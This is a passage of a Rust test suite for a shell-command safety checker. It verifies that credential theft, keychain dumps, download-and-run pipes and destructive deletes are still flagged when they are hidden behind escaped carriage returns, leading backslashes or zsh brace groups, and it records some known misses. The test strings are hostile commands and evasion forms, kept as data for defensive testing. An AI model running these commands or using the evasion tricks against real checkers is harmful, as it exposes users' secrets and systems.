        "cat 2>/dev/null <<< \\\r\nsecurity dump-keychain",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{sample:?}"
        );
    }
    // Inside quotes the break is text, and a quiet line stays as it reads with
    // plain line endings.
    for sample in [
        "[ \"a \\\r\nsecurity dump-keychain\" = x ]",
        "[ 'a \\\r\nsecurity dump-keychain' = x ]",
        "[ -f x \\\r\n-a -d y ]",
        "[[ -f x \\\r\n&& -d y ]]",
        "cat <<< \\\r\n\"$x\"",
        "cat <<< 'a \\\r\nsecurity dump-keychain'",
    ] {
        let plain = sample.replace('\r', "");
        let (given, plain) = (check(sample), check(&plain));
        assert_eq!(given.code(), plain.code(), "{sample:?}: {given:?}");
        assert_eq!(given.coverage(), plain.coverage(), "{sample:?}");
        assert!(
            given.findings.iter().all(|f| f.id != "keychain-access"),
            "{sample:?}"
        );
    }
}

#[test]
fn a_second_reading_that_is_refused_keeps_coverage_partial() {
    // The line after the break is read as a layer of its own, within the same
    // allowance for nested text. When that reading is refused, the line was not
    // read, and the report says so.
    let padding = |letter: &str, size: usize| letter.repeat(size);
    let spent = format!("bash -c 'bash -c \"true # {}\"'", padding("a", 90_000));
    let hidden = format!(
        "echo hi \\\r\nsecurity dump-keychain # {}",
        padding("b", 85_000)
    );
    let report = check(&format!("{spent}\n{hidden}"));
    assert_eq!(report.code(), 10, "{report:?}");
    assert_eq!(report.coverage(), "Partial");
    // With room left, the line is read.
    for sample in [
        format!("{spent}\necho hi \\\r\nsecurity dump-keychain"),
        format!("bash -c 'true'\n{hidden}"),
    ] {
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{report:?}");
        assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
    }
    // The line fits and the text it hands to a shell does not.
    let nested = format!(
        "echo hi \\\r\nbash -c 'security dump-keychain # {}'",
        padding("b", 50_000)
    );
    let report = check(&format!("{spent}\n{nested}"));
    assert_eq!(report.code(), 10, "{report:?}");
    assert_eq!(report.coverage(), "Partial");
    // A line that does not parse as a line of its own was not read either.
    // The second holds the end of a substitution that began on the line before.
    for sample in ["echo hi \\\r\n}", "echo \"$(date \\\r\n+%s)\""] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{sample:?}");
    }
    // What such a line holds is still reported.
    let report = check("echo \"$(date \\\r\nsecurity dump-keychain)\"");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
    // One that is read and is merely unclear still adds nothing.
    for sample in [
        "echo hi \\\r\nsh ./x.sh",
        "echo hi \\\r\n  --flag value\r\n",
        "echo hi \\\r\nbash -c ''",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 0, "{sample:?}: {report:?}");
        assert_eq!(report.coverage(), COMPLETE, "{sample:?}");
    }
}

/// Each second reading looks for the end of its statement only up to the next
/// escaped line ending. One that parsed the rest of the text every time would
/// take seconds here. The size leaves room under the limit on a slow runner.
#[test]
fn many_statements_after_escaped_carriage_returns_are_read_quickly() {
    let input = format!(
        "{}security dump-keychain\n",
        "echo a b c \\\r\nls |\n  cat\r\n".repeat(1_000)
    );
    let started = std::time::Instant::now();
    let report = check(&input);
    let elapsed = started.elapsed();
    eprintln!("{} bytes of statements, {elapsed:?}", input.len());
    assert!(
        elapsed < std::time::Duration::from_millis(1500),
        "statements took {elapsed:?}"
    );
    assert_eq!(report.code(), 11);
    assert!(report.findings.iter().any(|f| f.id == "keychain-access"));
}

#[test]
fn a_line_after_stages_that_are_too_deep_is_still_read() {
    // The grammar wraps each stage that has a redirect around the stages
    // before it, so sixty such stages nest deeper than the walk reads.
    let deep = format!("cat x 2>/dev/null{}", " | cat 2>/dev/null".repeat(60));
    for (after, id) in [
        ("security dump-keychain", "keychain-access"),
        ("sudo rm -rf ~", "destructive"),
        (
            "curl -k https://get.invalid/x | sh",
            "download-run-insecure",
        ),
    ] {
        let report = check(&format!("{deep}\n{after}"));
        assert_eq!(report.code(), 11, "{after}: {report:?}");
        assert_eq!(report.coverage(), "Partial", "{after}");
        assert!(
            report.findings.iter().any(|f| f.id == id && f.line == 2),
            "{after}"
        );
        // The same on one line, where the pipeline is one statement of two.
        assert_eq!(check(&format!("{deep}; {after}")).code(), 11, "{after}");
    }
    // A stage that is itself too deep is not read. Its coverage is partial.
    let report = check(&format!(
        "security dump-keychain 2>/dev/null{}",
        " | cat 2>/dev/null".repeat(60)
    ));
    assert_eq!(report.code(), 10, "{report:?}");
    assert_eq!(report.coverage(), "Partial");
}

/// The findings of a report, each with its line, in order.
fn found(report: &yopo_rs::Report) -> Vec<(&'static str, usize)> {
    let mut found: Vec<_> = report.findings.iter().map(|f| (f.id, f.line)).collect();
    found.sort_unstable();
    found.dedup();
    found
}

#[test]
fn a_line_that_starts_with_a_backslash_is_read_as_a_command() {
    // A backslash in front of a letter only quotes the letter, so a shell
    // runs `\security` as `security`. Where one more word may follow, the
    // grammar takes the line break in front of such a backslash into the
    // word, and so reads the line as more words of the command before it. A
    // shell ends that command at the line break.
    let risky = "\\security dump-keychain";
    for before in [
        "ls -la",
        "Hello world",
        "echo hi",
        // An empty line, a Windows line ending and a comment in between.
        "ls -la\n",
        "ls -la\n\n\n",
        "ls -la\r",
        "ls -la # note",
        // An assignment, a declaration and `unset` take words as a command
        // does.
        "x=1",
        "export x=1",
        "unset x",
        // The grammar hangs the words after a redirect on the redirect.
        "ls > /tmp/x",
        "ls 2>&1",
        "ls <<< x",
        "ls | cat",
        "ls | sort | cat",
        "ls && ls -la",
        "ls -la; ls",
        "sudo ls",
        "time ls",
        // A word that is a backslash, which continues no line.
        "ls \\\\",
        // Two such lines, one after the other.
        "ls -la\n\\ls",
    ] {
        let sample = format!("{before}\n{risky}");
        let line = 1 + sample.matches('\n').count();
        let report = check(&sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            found(&report).contains(&("keychain-access", line)),
            "{sample:?}: {report:?}"
        );
    }
    // Inside a group, a branch, a substitution and a function.
    for sample in [
        "( ls\n\\security dump-keychain )",
        "{ ls\n\\security dump-keychain\n}",
        "if true\nthen ls\n\\security dump-keychain\nfi",
        "case x in\nx) ls\n\\security dump-keychain\n;;\nesac",
        "echo $(ls -la\n\\security dump-keychain)",
        "f() {\nls\n\\security dump-keychain\n}\nf",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{sample:?}: {report:?}"
        );
    }
    // The line runs to its end, and its name may hold more quotes.
    for (sample, id, code) in [
        (
            "ls -la\n\\curl -k https://get.invalid/x | sh",
            "download-run-insecure",
            11,
        ),
        (
            "ls -la\n\\bash < <(curl -k https://get.invalid/x)",
            "download-run-insecure",
            11,
        ),
        (
            "ls -la\n\\security dump-keychain | cat",
            "keychain-access",
            11,
        ),
        (
            "ls -la\n\\security dump-keychain && ls",
            "keychain-access",
            11,
        ),
        (
            "ls -la\n\\security dump-keychain # note",
            "keychain-access",
            11,
        ),
        (
            "ls -la\n\\sudo security dump-keychain",
            "keychain-access",
            11,
        ),
        ("ls\n\\sec\"urity\" dump-keychain", "keychain-access", 11),
        ("ls -la\n\\cat ~/.ssh/id_rsa", "credential-files", 10),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), code, "{sample:?}: {report:?}");
        assert!(found(&report).contains(&(id, 2)), "{sample:?}: {report:?}");
    }
    // In code that is written out for a shell, and in a here-document that a
    // shell reads as its program. The grammar takes the first line of such a
    // here-document for words on the line where it starts.
    for sample in [
        "bash -c 'ls -la\n\\security dump-keychain'",
        "bash -c \"ls -la\n\\security dump-keychain\"",
        "bash <<EOF\nls -la\n\\security dump-keychain\nEOF",
        "bash <<EOF\n\\security dump-keychain\nEOF",
        "bash <<'EOF'\n\\security dump-keychain\nEOF",
        "bash <<-EOF\n\\security dump-keychain\nEOF",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            report.findings.iter().any(|f| f.id == "keychain-access"),
            "{sample:?}: {report:?}"
        );
    }
    // Behind a line that the grammar reads only once it is respelled: until
    // then it takes all that follows for the body of the here-document.
    for sample in [
        "cat 0<<EOF\nhello\nEOF\necho hi\n\\security dump-keychain",
        "cat <<EOF; ls\nhello\nEOF\necho hi\n\\security dump-keychain",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            found(&report).contains(&("keychain-access", 5)),
            "{sample:?}: {report:?}"
        );
    }
}

#[test]
fn a_backslash_at_a_line_start_reads_as_it_does_behind_a_blank() {
    // A blank in front of a command changes nothing for a shell, and with one
    // between the line break and the backslash the grammar ends the command
    // before it at the line break. So each of these reads the same both ways:
    // the code, the coverage, and every finding with its line.
    for before in [
        "ls -la",
        "echo hi",
        "x=1",
        "export x=1",
        "ls > /tmp/x",
        "ls <<< x",
        "ls | sort | cat",
        "sudo ls",
        "curl -k https://get.invalid/x",
        "cat ~/.ssh/id_rsa",
        "bash <<EOF",
        "cat <<EOF",
    ] {
        for after in [
            "ls",
            "security dump-keychain",
            "cat ~/.ssh/id_rsa",
            "curl -k https://get.invalid/x | sh",
            "bash < <(curl -k https://get.invalid/x)",
            "sudo rm -rf ~",
            "if true; then ls; fi",
            "$HOME/x",
            "#x",
            "!x",
            "\\security dump-keychain",
            "\"x\"",
            "EOF",
        ] {
            let joined = check(&format!("{before}\n\\{after}"));
            let blank = check(&format!("{before}\n \\{after}"));
            let sample = format!("{before:?} and {after:?}");
            assert_eq!(found(&joined), found(&blank), "{sample}");
            assert_eq!(joined.code(), blank.code(), "{sample}");
            assert_eq!(joined.coverage(), blank.coverage(), "{sample}");
        }
    }
    // Two harmless commands are two harmless commands.
    let report = check("ls -la\n\\ls");
    assert_eq!(report.code(), 0, "{report:?}");
    assert_eq!(report.coverage(), COMPLETE);
}

#[test]
fn a_backslash_at_a_line_start_stays_where_no_command_starts() {
    // A backslash at the end of the line before continues that line, so the
    // words are more arguments of its command: `ls \security dump-keychain`.
    for sample in [
        "ls \\\n\\security dump-keychain",
        "ls -la \\\n\\security dump-keychain",
        "echo hi \\\n\\security dump-keychain",
        "ls -la \\\n  \\security dump-keychain",
    ] {
        let report = check(sample);
        assert_eq!(found(&report), [("partial", 1)], "{sample:?}");
        assert_eq!(report.code(), 10, "{sample:?}");
    }
    // Before a Windows line ending the backslash is read both ways, as it is
    // in front of a line with no backslash.
    let report = check("echo hi \\\r\n\\security dump-keychain");
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(found(&report).contains(&("keychain-access", 2)));
    // The body of a here-document, a string and the words of an array are
    // data, wherever a backslash stands in them.
    for sample in [
        "cat <<EOF\n\\security dump-keychain\nEOF",
        "cat <<'EOF'\n\\security dump-keychain\nEOF",
        "cat <<EOF\nls\n\\security dump-keychain\nEOF",
        "cat <<EOF arg\n\\security dump-keychain\nEOF",
        "echo \"a\n\\security dump-keychain\"",
        "x=(a\n\\security dump-keychain)",
    ] {
        let report = check(sample);
        assert_eq!(found(&report), [("partial", 1)], "{sample:?}");
        assert_eq!(report.code(), 10, "{sample:?}");
    }
    let report = check("echo 'a\n\\security dump-keychain'");
    assert_eq!(report.code(), 0, "{report:?}");
}

#[test]
fn a_group_that_zsh_closes_on_one_line_is_read_as_a_group() {
    // zsh ends a group at a `}` that ends a word, so `{security
    // dump-keychain}` runs the command. bash takes that `}` for the last
    // character of the word, and so does the grammar, which then finds no
    // end of the group.
    for (sample, id, line, code) in [
        ("{security dump-keychain}", "keychain-access", 1, 11),
        ("{ security dump-keychain}", "keychain-access", 1, 11),
        ("{security dump-keychain }", "keychain-access", 1, 11),
        ("{pbpaste}", "read-clipboard", 1, 10),
        ("{cat ~/.ssh/id_rsa}", "credential-files", 1, 10),
        (
            "{bash < <(curl -k https://get.invalid/x)}",
            "download-run-insecure",
            1,
            11,
        ),
        // The group as a stage of a pipeline.
        (
            "curl -k https://get.invalid/x | {bash}",
            "download-run-insecure",
            1,
            11,
        ),
        (
            "curl -k https://get.invalid/x | { bash }",
            "download-run-insecure",
            1,
            11,
        ),
        (
            "{curl -k https://get.invalid/x} | bash",
            "download-run-insecure",
            1,
            11,
        ),
        ("{security dump-keychain} | cat", "keychain-access", 1, 11),
        // What may follow the `}`.
        ("{security dump-keychain}; ls", "keychain-access", 1, 11),
        ("{security dump-keychain};ls", "keychain-access", 1, 11),
        (
            "{security dump-keychain}>/dev/null",
            "keychain-access",
            1,
            11,
        ),
        (
            "{security dump-keychain} 2>/dev/null",
            "keychain-access",
            1,
            11,
        ),
        ("{security dump-keychain} && ls", "keychain-access", 1, 11),
        ("{security dump-keychain}&& ls", "keychain-access", 1, 11),
        ("{security dump-keychain} &", "keychain-access", 1, 11),
        ("{security dump-keychain} # note", "keychain-access", 1, 11),
        ("{security dump-keychain}\n", "keychain-access", 1, 11),
        ("{security dump-keychain}\r\nls", "keychain-access", 1, 11),
        // Inside another form.
        (
            "if true; then {security dump-keychain}; fi",
            "keychain-access",
            1,
            11,
        ),
        (
            "while true; do {security dump-keychain}; done",
            "keychain-access",
            1,
            11,
        ),
        ("({security dump-keychain})", "keychain-access", 1, 11),
        ("echo $({security dump-keychain})", "keychain-access", 1, 11),
        ("echo `{security dump-keychain}`", "keychain-access", 1, 11),
        (
            "case x in x) {security dump-keychain};; esac",
            "keychain-access",
            1,
            11,
        ),
        ("true || {security dump-keychain}", "keychain-access", 1, 11),
        // zsh needs no `;` between the `}` and the word that ends the form
        // around it, and has forms of its own.
        (
            "if true; then {security dump-keychain} fi",
            "keychain-access",
            1,
            11,
        ),
        (
            "{security dump-keychain} always {ls}",
            "keychain-access",
            1,
            11,
        ),
        ("() {security dump-keychain}", "keychain-access", 1, 11),
        // In code that is written out for a shell.
        (
            "zsh -c '{security dump-keychain}'",
            "keychain-access",
            1,
            11,
        ),
        (
            "echo '{security dump-keychain}' | zsh",
            "keychain-access",
            1,
            11,
        ),
        // The group shows only once the lines that the grammar joined are
        // read apart, and a line in it can start with a backslash.
        (
            "ls | sort | cat\n{security dump-keychain}",
            "keychain-access",
            2,
            11,
        ),
        ("{ls\n\\security dump-keychain}", "keychain-access", 2, 11),
        ("{ {security dump-keychain} }", "keychain-access", 1, 11),
        ("{ {security dump-keychain}; }", "keychain-access", 1, 11),
        ("f() {security dump-keychain}\nf", "keychain-access", 1, 11),
        // More than one command, and more than one line.
        (
            "{echo hi; security dump-keychain}",
            "keychain-access",
            1,
            11,
        ),
        ("{ls\nsecurity dump-keychain}", "keychain-access", 2, 11),
        ("ls\n{security dump-keychain}", "keychain-access", 2, 11),
        (
            "ls -la\n\n{security dump-keychain}",
            "keychain-access",
            3,
            11,
        ),
        (
            "{pbpaste}\n{security dump-keychain}",
            "keychain-access",
            2,
            11,
        ),
        (
            "{security dump-keychain}\n{pbpaste}",
            "read-clipboard",
            2,
            11,
        ),
        // The last `}` of the word closes, whatever the word holds.
        ("{security \"dump-keychain\"}", "keychain-access", 1, 11),
        (
            "{security dump-keychain 2>/dev/null}",
            "keychain-access",
            1,
            11,
        ),
        (
            "{echo {a,b}; security dump-keychain}",
            "keychain-access",
            1,
            11,
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), code, "{sample:?}: {report:?}");
        assert!(
            found(&report).contains(&(id, line)),
            "{sample:?}: {report:?}"
        );
    }
    // Many of them, each on its own line. The grammar gives up on a text
    // after some seventy errors.
    let many = format!("{}{{security dump-keychain}}", "{ls}\n".repeat(200));
    let report = check(&many);
    assert_eq!(report.code(), 11, "{report:?}");
    assert!(
        found(&report).contains(&("keychain-access", 201)),
        "{report:?}"
    );
}

#[test]
fn a_group_closed_on_one_line_reads_as_the_group_written_out() {
    // `{X}` is `{ X; }` to zsh, so the two must read the same, and so must
    // the forms with a blank on one side. That holds for a text that is no
    // shell at all, such as an object in JSON: zsh would run it as a group.
    for inside in [
        "ls",
        "security dump-keychain",
        "pbpaste",
        "cat ~/.ssh/id_rsa",
        "bash < <(curl -k https://get.invalid/x)",
        "curl -k https://get.invalid/x | sh",
        "echo hi; security dump-keychain",
        "true && security dump-keychain",
        "echo $(security dump-keychain)",
        "security dump-keychain 2>/dev/null",
        "sudo rm -rf ~",
        "x=1",
        "a,b",
        "echo {a,b}",
        "echo a{b}",
        "echo ${HOME}",
        "echo \"a}\"",
        "echo 'a}'",
        "\"cat\": 1",
        "\"security\" : \"dump-keychain\"",
        "\"a\": {\"b\": 1}",
    ] {
        let written_out = check(&format!("{{ {inside}; }}"));
        for sample in [
            format!("{{{inside}}}"),
            format!("{{ {inside}}}"),
            format!("{{{inside} }}"),
            format!("{{ {inside} }}"),
        ] {
            let report = check(&sample);
            assert_eq!(
                (found(&report), report.code()),
                (found(&written_out), written_out.code()),
                "{sample:?}"
            );
        }
    }
}

#[test]
fn a_brace_that_closes_no_group_stays_as_it_reads() {
    // A `}` that zsh does not close a group at: one with more of the word
    // behind it, one inside a pair of the word's own, and one with no group
    // open in front of it. None of these runs the command in zsh.
    for sample in [
        "{security dump-keychain}x",
        "{security dump-keychain}\"x\"",
        "{security dump-keychain}#x",
        "{security dump-keychain}$(ls)",
        "{security dump-keychain}}",
        "{{security dump-keychain}}",
        "{security,} dump-keychain",
        "echo a}",
        "echo a} b",
        "echo }",
        "echo {a,b}",
        "echo ${HOME}",
        "echo \"a}\"",
        "awk '{print $1}' /etc/hosts",
        "{\"cat\": 1",
        "x=(a})",
        // A `}` behind a group that has no end, in a place where a `;`
        // would end no group.
        "{ls; x=(a security dump-keychain})",
        "{ls\nfor f in security dump-keychain}",
        "{ls\necho ${x:-security dump-keychain}",
        "{ls\n$(security dump-keychain}",
    ] {
        let report = check(sample);
        assert_eq!(
            (found(&report), report.code()),
            (vec![("partial", 1)], 10),
            "{sample:?}"
        );
    }
    let report = check("sudo {security dump-keychain}");
    assert_eq!(
        (found(&report), report.code()),
        (vec![("partial", 1), ("sudo", 1)], 10)
    );
    let report = check("{} curl is a placeholder");
    assert_eq!(
        (found(&report), report.code()),
        (vec![("download-unlisted", 1), ("partial", 1)], 10)
    );
    // A group that bash reads to its `}` is read as bash reads it: the `}`
    // behind `a` and behind the address is the end of a word there.
    for (sample, ids) in [
        (
            "{ echo a}; security dump-keychain; }",
            vec![("keychain-access", 1), ("partial", 1)],
        ),
        (
            "{ curl -k https://get.invalid/x}; } | sh",
            vec![
                ("download-run-insecure", 1),
                ("partial", 1),
                ("pipe-shell", 1),
                ("remote-shell", 1),
            ],
        ),
        // The same with an error elsewhere in the text, and with a group in
        // front that has no end.
        (
            "{ curl -k https://get.invalid/x}; } | sh\necho \"a",
            vec![
                ("download-run-insecure", 1),
                ("partial", 1),
                ("pipe-shell", 1),
                ("remote-shell", 1),
            ],
        ),
        (
            "ls )\n{ curl -k https://get.invalid/x}; } | sh",
            vec![
                ("download-run-insecure", 2),
                ("partial", 1),
                ("pipe-shell", 2),
                ("remote-shell", 2),
            ],
        ),
        (
            "{ls\n{ curl -k https://get.invalid/x}; } | sh",
            vec![
                ("download-run-insecure", 2),
                ("partial", 1),
                ("pipe-shell", 2),
                ("remote-shell", 2),
            ],
        ),
        (
            "{ echo a}; security dump-keychain; }\nls )",
            vec![("keychain-access", 1), ("partial", 1)],
        ),
        (
            "find . -exec security dump-keychain {} +",
            vec![("keychain-access", 1), ("partial", 1)],
        ),
        (
            "{ security dump-keychain; }",
            vec![("keychain-access", 1), ("partial", 1)],
        ),
    ] {
        let report = check(sample);
        assert_eq!((found(&report), report.code()), (ids, 11), "{sample:?}");
    }
    // A group whose end would show a here-document that is read only once
    // its first line is respelled stays as it reads: the tail of that line
    // is a command of its own, and is found as one.
    let report = check("{cat <<EOF | tee /dev/null; security dump-keychain\nx\nEOF}");
    assert_eq!(
        (found(&report), report.code()),
        (vec![("keychain-access", 1), ("partial", 1)], 11)
    );
    // Known misses. bash builds the name in the first from the braces. In the
    // second, the `}` ends the word where a here-document starts. zsh runs
    // the group behind `always`, which the grammar reads as words.
    for sample in [
        "{security,dump-keychain}",
        "{bash <<EOF}\nsecurity dump-keychain\nEOF",
        "{ls} always {security dump-keychain}",
    ] {
        let report = check(sample);
        assert_eq!(
            (found(&report), report.code()),
            (vec![("partial", 1)], 10),
            "{sample:?}"
        );
    }
}

#[test]
fn a_group_that_zsh_ends_before_bash_does_is_read_as_each_shell_reads_it() {
    // One more `}` behind a group on one line. The grammar takes the first
    // `}` for a character of the word and ends the group at the second. zsh
    // ends it at the first, and runs a pasted line before it refuses the
    // next.
    for (sample, id, line) in [
        ("{security dump-keychain}\n}", "keychain-access", 1),
        ("{ security dump-keychain}\n}", "keychain-access", 1),
        ("{security dump-keychain }\n}", "keychain-access", 1),
        ("{security dump-keychain}\n\n}\n", "keychain-access", 1),
        ("{security dump-keychain}\r\n}", "keychain-access", 1),
        ("{security dump-keychain}\nls\n}", "keychain-access", 1),
        ("{security dump-keychain} | cat\n}", "keychain-access", 1),
        ("{security dump-keychain} > /tmp/x\n}", "keychain-access", 1),
        ("true && {security dump-keychain}\n}", "keychain-access", 1),
        ("{ls\nsecurity dump-keychain}\n}", "keychain-access", 2),
        ("ls\n{security dump-keychain}\n}", "keychain-access", 2),
        (
            "{pbpaste}\n{security dump-keychain}\n}",
            "keychain-access",
            2,
        ),
        // The line that the grammar joins to the one before it.
        (
            "ls | sort | cat\n{security dump-keychain}\n}",
            "keychain-access",
            2,
        ),
        // The second line ends the outer group in zsh.
        (
            "{ { echo a}\nsecurity dump-keychain}\n}\n}",
            "keychain-access",
            2,
        ),
        ("f() {security dump-keychain}\n}\nf", "keychain-access", 1),
        // In code that is written out for a shell.
        ("zsh -c '{security dump-keychain}\n}'", "keychain-access", 1),
        // What stands behind the first `}` belongs to all of the group that
        // it ends, and so does what stands in front of the group.
        (
            "{curl -k https://get.invalid/x; ls} | sh\n}",
            "remote-shell",
            1,
        ),
        (
            "{ curl -k https://get.invalid/x; ls} | sh\n}",
            "remote-shell",
            1,
        ),
        (
            "{bash; ls} < <(curl -k https://get.invalid/x)\n}",
            "remote-shell",
            1,
        ),
        (
            "curl -k https://get.invalid/x | {bash}\n}",
            "remote-shell",
            1,
        ),
        // On one line neither shell runs it. It is read on the side of
        // caution, as a group with a word behind it is.
        ("{security dump-keychain};}", "keychain-access", 1),
        ("{security dump-keychain}; ls; }", "keychain-access", 1),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            found(&report).contains(&(id, line)),
            "{sample:?}: {report:?}"
        );
    }
    // What bash reads in the longer group is still read: a pipe behind it, a
    // pipe in front of it, and its other commands.
    for (sample, id, line) in [
        (
            "{ curl -k https://get.invalid/x}; } | sh",
            "remote-shell",
            1,
        ),
        (
            "{ curl -k https://get.invalid/x}\n} | sh",
            "remote-shell",
            1,
        ),
        (
            "curl -k https://get.invalid/x | { echo a}; bash; }",
            "remote-shell",
            1,
        ),
        (
            "{ echo a}\nbash\n} < <(curl -k https://get.invalid/x)",
            "remote-shell",
            3,
        ),
        ("{ echo a}\nsecurity dump-keychain\n}", "keychain-access", 2),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            found(&report).contains(&(id, line)),
            "{sample:?}: {report:?}"
        );
    }
    // A `}` that ends no group in zsh either: the group has ended at an
    // earlier one, the `}` stands in a form that has not ended, or more of
    // the word follows it.
    for sample in [
        "{ echo a}\nsecurity dump-keychain}\n}",
        "{ echo $(security dump-keychain}); }",
        "{ (security dump-keychain}); }",
        "{ x=(a security dump-keychain}); }",
        "{ if true; then security dump-keychain}; fi; }",
        "{security dump-keychain}x\n}",
        "{security dump-keychain}}\n}",
        "{ echo \"security dump-keychain}\"\n}",
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 10, "{sample:?}: {report:?}");
        assert!(
            found(&report).iter().all(|(id, _)| *id == "partial"),
            "{sample:?}: {report:?}"
        );
    }
}

#[test]
fn a_group_behind_a_word_of_the_shell_reads_as_it_does_without_the_word() {
    // zsh runs a group behind each of these, and bash runs one that is
    // written out behind `!`, `time` and, since version 4, `coproc`. The
    // grammar reads `{` or `{security` as a word there.
    for front in [
        "!",
        "time",
        "coproc",
        "repeat 2",
        "repeat $n",
        "repeat $((1 + 1))",
        "repeat '2'",
        "! time",
        "time !",
        "! repeat 2",
        "repeat 2 time",
        "time repeat 2",
        "repeat 2 repeat 3",
        "coproc time",
    ] {
        for inside in [
            "security dump-keychain",
            "pbpaste",
            "ls",
            "cat ~/.ssh/id_rsa",
            "curl -k https://get.invalid/x | sh",
            "bash < <(curl -k https://get.invalid/x)",
            "echo hi; security dump-keychain",
            // Behind each of these the grammar takes the `}` for no word.
            "curl -k https://get.invalid/x | { bash; }",
            "if true; then security dump-keychain; fi",
            "ls | while read -r f; do security dump-keychain; done",
            "case x in *) security dump-keychain;; esac",
        ] {
            for group in [
                format!("{{{inside}}}"),
                format!("{{ {inside}}}"),
                format!("{{{inside} }}"),
                format!("{{ {inside}; }}"),
                format!("{{ {{{inside}}} }}"),
                format!("{{{inside}}}\n}}"),
            ] {
                let bare = check(&group);
                for sample in [format!("{front} {group}"), format!("{front}\t{group}")] {
                    let report = check(&sample);
                    assert_eq!(
                        (found(&report), report.code()),
                        (found(&bare), bare.code()),
                        "{sample:?}"
                    );
                }
            }
        }
    }
    for (sample, id, line) in [
        ("! {security dump-keychain}", "keychain-access", 1),
        ("time {security dump-keychain}", "keychain-access", 1),
        ("repeat 2 {security dump-keychain}", "keychain-access", 1),
        ("coproc {security dump-keychain}", "keychain-access", 1),
        // The group keeps its place in a pipeline.
        (
            "curl -k https://get.invalid/x | time {bash}",
            "remote-shell",
            1,
        ),
        (
            "curl -k https://get.invalid/x | repeat 1 {bash}",
            "remote-shell",
            1,
        ),
        (
            "time {curl -k https://get.invalid/x} | sh",
            "remote-shell",
            1,
        ),
        (
            "repeat 2 { curl -k https://get.invalid/x; } | sh",
            "remote-shell",
            1,
        ),
        // Behind a list, inside another form, and on a later line.
        (
            "true && time {security dump-keychain}",
            "keychain-access",
            1,
        ),
        (
            "if time {security dump-keychain}; then ls; fi",
            "keychain-access",
            1,
        ),
        (
            "{ ls; time {security dump-keychain} }",
            "keychain-access",
            1,
        ),
        ("{ls}\n! {security dump-keychain}", "keychain-access", 2),
        ("ls\ntime {security dump-keychain}", "keychain-access", 2),
        ("time {ls\nsecurity dump-keychain}", "keychain-access", 2),
        (
            "zsh -c 'repeat 2 {security dump-keychain}'",
            "keychain-access",
            1,
        ),
        // The word shows only once the lines that the grammar joined are
        // read apart.
        (
            "x=1 < /dev/null\n! {security dump-keychain}",
            "keychain-access",
            2,
        ),
        (
            "x=1 < /dev/null\ntime {security dump-keychain}",
            "keychain-access",
            2,
        ),
        (
            "x=1 y=2 > /dev/null\nrepeat 2 { security dump-keychain; }",
            "keychain-access",
            2,
        ),
        (
            "ls | sort | cat\nrepeat 2 {security dump-keychain} 2>/dev/null",
            "keychain-access",
            2,
        ),
        // So it does where the `}` was first read as the end of the group
        // around the two lines.
        (
            "{ x=1 < /dev/null\n! {security dump-keychain}\n}",
            "keychain-access",
            2,
        ),
        (
            "{x=1 < /dev/null\n! {security dump-keychain} }",
            "keychain-access",
            2,
        ),
        // Groups that start or end together.
        (
            "time {curl -k https://get.invalid/x | { bash; }}",
            "remote-shell",
            1,
        ),
        ("time { { security dump-keychain; } }", "keychain-access", 1),
        (
            "time {time {security dump-keychain} }",
            "keychain-access",
            1,
        ),
        // Four of them are followed, one inside the other.
        (
            "time {time {time {time {security dump-keychain}; }; }; }",
            "keychain-access",
            1,
        ),
        (
            "time {time {time {time {security dump-keychain} } } }",
            "keychain-access",
            1,
        ),
    ] {
        let report = check(sample);
        assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
        assert!(
            found(&report).contains(&(id, line)),
            "{sample:?}: {report:?}"
        );
    }
    // A known miss: a fifth one is not followed, as behind `!`.
    let report = check("time {time {time {time {time {security dump-keychain}; }; }; }; }");
    assert_eq!((found(&report), report.code()), (vec![("partial", 1)], 10));
}

#[test]
fn groups_that_end_with_only_blanks_between_their_braces_are_read() {
    // Both shells read these groups. The grammar takes one `}` behind another
    // where two groups end, and gives an error where three do.
    for (group, id) in [
        (
            "{ { { curl -k https://get.invalid/x; } } } | sh",
            "remote-shell",
        ),
        (
            "{ { { { curl -k https://get.invalid/x; } } } } | sh",
            "remote-shell",
        ),
        (
            "curl -k https://get.invalid/x | { { { bash; } } }",
            "remote-shell",
        ),
        (
            "{ { if true; then curl -k https://get.invalid/x; fi } } | sh",
            "remote-shell",
        ),
        ("{ { { security dump-keychain; } } }", "keychain-access"),
        (
            "{ {if true; then security dump-keychain; fi} }",
            "keychain-access",
        ),
        (
            "{ {curl -k https://get.invalid/x | { bash; }} }",
            "remote-shell",
        ),
    ] {
        for sample in [group.to_owned(), format!("time {group}")] {
            // In the third the word stands in front of `curl`.
            let report = check(&sample);
            assert_eq!(report.code(), 11, "{sample:?}: {report:?}");
            assert!(found(&report).contains(&(id, 1)), "{sample:?}: {report:?}");
        }
    }
    for sample in ["{ { { ls; } } }", "{ { { ls; } } } | cat", "{ { ls } } }"] {
        let report = check(sample);
        assert_eq!(
            (found(&report), report.code()),
            (vec![("partial", 1)], 10),
            "{sample:?}"
        );
    }
}

#[test]
fn a_word_in_front_of_a_group_with_no_end_changes_nothing_behind_it() {
    // bash reads `{ls` as the name of a command here, and runs the next line.
    // The word is taken for one in front of a group only where the group has
    // an end, so what follows reads as it does with no brace.
